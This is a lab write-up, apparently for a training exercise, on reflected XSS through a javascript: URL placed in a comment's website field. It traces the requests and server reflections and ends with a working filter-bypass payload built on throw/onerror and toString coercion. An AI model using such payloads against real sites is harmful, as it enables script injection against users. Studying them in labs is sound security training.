## Lab Information

- **Type:** Reflected XSS
    
- **Context:** JavaScript URL inside `href`
    
- **Functionality:** Comment / website field
    
- **Protection:** Some characters are blocked/sanitized
    
- **Goal:** Execute `alert()` with `1337` somewhere in the alert message.
    

---

## 1. Lab Description

The application reflects the user-controlled `website` value into an anchor's `href`.

The lab initially looks trivial because the sink is a JavaScript URL:

```html
<a href="javascript:...">
```

However, the application performs filtering/validation on the supplied URL and blocks some characters or URL formats.

The challenge is therefore to understand how the application parses the value and how the browser/JavaScript engine subsequently interprets it.

---

# 2. Initial Request

I submitted a comment containing:

```http
POST /post/comment HTTP/2

csrf=<csrf-token>&postId=1&comment=<script>alert()</script>&name=aaaaaaaa&email=aaaaa%40asdsd.com&website=http://example.com\javascript:alert(1)
```

The comment itself was not the interesting part.

The important parameter was:

```text
website=http://example.com\javascript:alert(1)
```

---

# 3. Reflection Point

When viewing the post:

```http
GET /post?postId=1 HTTP/2
```

the application reflected the value into:

```html
<a href="http://example.com\\javascript:alert(1)">
```

This showed that the application escapes backslashes:

```text
\ → \\
```

Therefore, trying to escape the JavaScript context with backslashes was not immediately useful.

---

# 4. Direct JavaScript URL Attempt

I tried:

```text
website=javascript:alert(1337)
```

and received:

```text
Invalid website.
```

I also tried URL encoding:

```text
website=javascript:alert%281337%29
```

but the application still rejected it.

This indicates that the application validates the URL rather than simply reflecting arbitrary text.

---

# 5. URL Parsing Behavior

I discovered another important behavior by submitting:

```text
http://foo?&javascript:alert(1337)
```

The resulting HTML was:

```html
href="http://foo?"
```

This is important because the application is processing/parsing the supplied value as a URL.

The part after:

```text
?
```

is treated as query-string data rather than becoming part of the JavaScript URL.

---

# 6. Understanding the Intended Sink

The important sink can be represented as:

```html
<a href="javascript:...">
```

A normal example of a JavaScript URL is:

```html
<a href="javascript:fetch('/post/comment', {method: 'POST', body: 'postId=1'})">
    Back to blog
</a>
```

The goal is to get JavaScript execution through this URL while bypassing the application's character filtering.

---

# 7. Final JavaScript Technique

The successful technique uses JavaScript expressions and type coercion to avoid relying on characters that are filtered.

The payload used was:

```javascript
javascript:fetch('/post/comment', {method: 'POST', body: 'postId=1'}, x=x=>{throw/**/onerror=alert,1337}, toString=x, window+'', {x:''})
```

The important part is:

```javascript
x=x=>{throw/**/onerror=alert,1337}
```

This creates a function and uses JavaScript's expression evaluation/type coercion behavior.

The payload eventually causes:

```javascript
alert(1337)
```

to execute.

---

# 8. Payload Breakdown

### JavaScript URL

```javascript
javascript:
```

This tells the browser to execute the content as JavaScript when the link is activated.

### `fetch()`

```javascript
fetch('/post/comment', {method: 'POST', body: 'postId=1'})
```

This provides a JavaScript expression that can be used as part of the payload and is also useful for demonstrating that arbitrary JavaScript execution has been reached.

### Arrow function

```javascript
x=x=>{...}
```

Creates a function assigned to `x`.

### `throw`

```javascript
throw/**/onerror=alert,1337
```

The comment:

```javascript
/**/
```

acts as whitespace between tokens without introducing a normal space character.

The expression assigns:

```javascript
onerror = alert
```

and uses:

```javascript
1337
```

as the thrown value.

The important objective is that the browser eventually invokes:

```javascript
alert(1337)
```

---

# 9. Attack Flow

```text
User-controlled website
        ↓
Reflected into href
        ↓
href is interpreted as JavaScript URL
        ↓
Direct javascript:alert(1337) is blocked
        ↓
Understand URL parsing / character filtering
        ↓
Construct JavaScript expression without blocked characters
        ↓
Use JavaScript coercion / expression evaluation
        ↓
onerror = alert
        ↓
alert(1337)
```

---

# 10. Key Observations

### Observation 1 — Backslash escaping

Input:

```text
http://example.com\javascript:alert(1)
```

Output:

```html
href="http://example.com\\javascript:alert(1)"
```

So:

```text
\ → \\
```

---

### Observation 2 — Direct JavaScript URLs are blocked

```text
javascript:alert(1337)
```

returns:

```text
Invalid website.
```

Therefore, simply injecting a JavaScript URL is insufficient.

---

### Observation 3 — URL parsing matters

Input:

```text
http://foo?&javascript:alert(1337)
```

became:

```html
href="http://foo?"
```

This demonstrates that the server is parsing/sanitizing the supplied value as a URL.

---

### Observation 4 — Think beyond simple payloads

When a filter blocks obvious payloads such as:

```javascript
javascript:alert(1337)
```

don't immediately assume XSS is impossible.

Analyze:

```text
Input
 ↓
Server-side validation
 ↓
URL parsing
 ↓
HTML reflection
 ↓
Browser URL parsing
 ↓
JavaScript parsing/evaluation
```

Each stage may interpret the same string differently.

---

# Final Payload

```javascript
javascript:fetch('/post/comment', {method: 'POST', body: 'postId=1'}, x=x=>{throw/**/onerror=alert,1337}, toString=x, window+'', {x:''})
```

### Main takeaway

**The vulnerability exists because attacker-controlled data reaches a `javascript:` URL. The defense only blocks obvious characters/patterns, so the solution is to construct JavaScript execution using JavaScript's own parsing, expression, and coercion behavior rather than relying on a straightforward `javascript:alert(1337)` payload.**